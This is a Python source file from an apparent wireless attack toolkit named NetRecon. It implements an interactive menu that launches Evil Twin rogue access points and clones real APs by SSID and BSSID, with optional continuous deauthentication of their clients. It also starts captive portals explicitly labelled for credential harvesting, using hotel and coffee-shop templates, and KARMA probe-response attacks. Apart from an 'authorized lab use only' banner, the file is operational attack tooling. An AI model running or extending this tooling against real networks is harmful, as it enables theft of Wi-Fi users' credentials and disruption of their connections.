"""
NetRecon — Evil Twin TUI Menu
InquirerPy-based guided menu for Evil Twin, captive portal, and KARMA.
"""

from __future__ import annotations
import threading
import time

from InquirerPy import inquirer
from InquirerPy.separator import Separator

from netrecon.utils.console import console, print_section, print_info, print_success, print_error
from netrecon.menus.helpers import pause, ask_text, ask_number


def evil_twin_menu() -> None:
    """Evil Twin submenu loop."""
    while True:
        console.print("\n[title]━━━ 👿 EVIL TWIN / ROGUE AP ━━━[/title]")
        console.print("[danger]  ⚠  AUTHORIZED LAB USE ONLY[/danger]")
        choice = inquirer.select(
            message="Select operation:",
            pointer="❯", qmark="",
            choices=[
                {"name": "👿  Evil Twin AP    — Open or WPA2 rogue AP",         "value": "et_open"},
                {"name": "🔄  Clone Real AP   — Copy SSID/BSSID/channel",        "value": "clone"},
                {"name": "🔑  Captive Portal  — Credential harvesting portal",   "value": "portal"},
                {"name": "📡  KARMA Attack    — Respond to all probe requests",  "value": "karma"},
                Separator(),
                {"name": "⬅  Back",                                              "value": "back"},
            ],
        ).execute()

        if choice == "back":
            return

        {
            "et_open": _tui_et_open,
            "clone":   _tui_clone,
            "portal":  _tui_portal,
            "karma":   _tui_karma,
        }[choice]()


# ── Open/WPA2 AP ──────────────────────────────────────────────────────────────

def _tui_et_open() -> None:
    print_section("Rogue Access Point")
    ssid      = ask_text("SSID to broadcast:", "FreeWifi")
    channel   = int(ask_number("Channel:", 6, 1, 14))
    interface = ask_text("AP interface (not monitor):", "wlan1")
    security  = inquirer.select("Security:", choices=["open", "wpa2"], pointer="❯").execute()
    password  = ask_text("WPA2 password (blank for open):", "") if security == "wpa2" else ""

    _run_evil_twin(ssid, channel, interface, security, password, bssid=None, portal=None)
    pause()


# ── Clone ─────────────────────────────────────────────────────────────────────

def _tui_clone() -> None:
    print_section("Clone Real AP")
    bssid     = ask_text("Target BSSID (AA:BB:CC:DD:EE:FF):")
    ssid      = ask_text("SSID to clone:")
    channel   = int(ask_number("Channel:", 6, 1, 14))
    interface = ask_text("AP interface:", "wlan1")
    add_deauth = inquirer.confirm("Continuously deauth clients from real AP?", default=False).execute()
    mon_iface = ask_text("Monitor interface for deauth:", "wlan0mon") if add_deauth else None

    _run_evil_twin(ssid, channel, interface, "open", "", bssid=bssid, portal=None,
                   deauth=add_deauth, ap_bssid=bssid, mon_iface=mon_iface or "wlan0mon")
    pause()


# ── Portal ────────────────────────────────────────────────────────────────────

def _tui_portal() -> None:
    print_section("Evil Twin + Captive Portal")
    ssid      = ask_text("SSID:", "FreeWifi")
    channel   = int(ask_number("Channel:", 6, 1, 14))
    interface = ask_text("AP interface:", "wlan1")
    template  = inquirer.select(
        "Portal template:",
        choices=["default", "hotel", "coffee"],
        pointer="❯",
    ).execute()
    session_dir = ask_text("Session dir:", "output/sessions/evil_twin")

    from netrecon.modules.captive_portal import CaptivePortal
    portal = CaptivePortal(template=template, session_dir=session_dir)
    portal.start()
    print_success(f"Portal started (template={template}) on :80")

    _run_evil_twin(ssid, channel, interface, "open", "", bssid=None, portal=portal)
    portal.stop()
    pause()


# ── KARMA ─────────────────────────────────────────────────────────────────────

def _tui_karma() -> None:
    print_section("KARMA Attack")
    interface   = ask_text("Monitor interface:", "wlan0mon")
    session_dir = ask_text("Session dir:", "output/sessions/karma")
    duration    = int(ask_number("Duration sec (0=unlimited):", 0, 0))

    from netrecon.modules.karma_attacker import KARMAAttacker
    from rich.live import Live
    from rich.table import Table
    from rich import box

    karma_a = KARMAAttacker(interface=interface, session_dir=session_dir)
    karma_a.start()
    deadline = time.time() + duration if duration > 0 else float("inf")

    t = Table(title="[bold bright_cyan]📡 KARMA Probes[/bold bright_cyan]",
              box=box.ROUNDED, border_style="bright_cyan")
    t.add_column("Time",  style="cyan",   width=10)
    t.add_column("SSID",  style="bright_green")

    print_info("KARMA active — Ctrl+C to stop.")
    try:
        with Live(t, console=console, refresh_per_second=2):
            last = 0
            while karma_a._running:
                ssids = karma_a.get_probed_ssids()
                if len(ssids) != last:
                    for entry in ssids[last:]:
                        t.add_row(entry["first_seen"], entry["ssid"])
                    last = len(ssids)
                if time.time() >= deadline:
                    break
                time.sleep(0.5)
    except KeyboardInterrupt:
        pass
    finally:
        karma_a.stop()
        print_success(f"KARMA done. {karma_a.probe_count()} unique SSIDs captured.")
    pause()


# ── Shared runner ─────────────────────────────────────────────────────────────

def _run_evil_twin(
    ssid, channel, interface, security, password, bssid=None,
    portal=None, deauth=False, ap_bssid=None, mon_iface="wlan0mon",
) -> None:
    from netrecon.modules.evil_twin import EvilTwinAP
    from netrecon.commands.evil_twin_cmds import _build_evil_twin_panel, _start_deauth_loop
    from rich.live import Live

    ap = EvilTwinAP(ssid=ssid, channel=channel, interface=interface,
                    security=security, password=password, bssid=bssid)
    if bssid:
        ap.clone_target(bssid, ssid, channel)

    ap.start()
    print_success(f"AP '{ssid}' active on {interface} ch{channel}")

    if deauth and ap_bssid:
        _start_deauth_loop(ap_bssid, mon_iface)

    start = time.time()
    try:
        with Live(console=console, refresh_per_second=2) as live:
            while ap.is_running():
                live.update(_build_evil_twin_panel(ap, portal, time.time() - start))
                time.sleep(0.5)
    except KeyboardInterrupt:
        pass
    finally:
        ap.stop()
        print_success("Evil Twin AP stopped.")
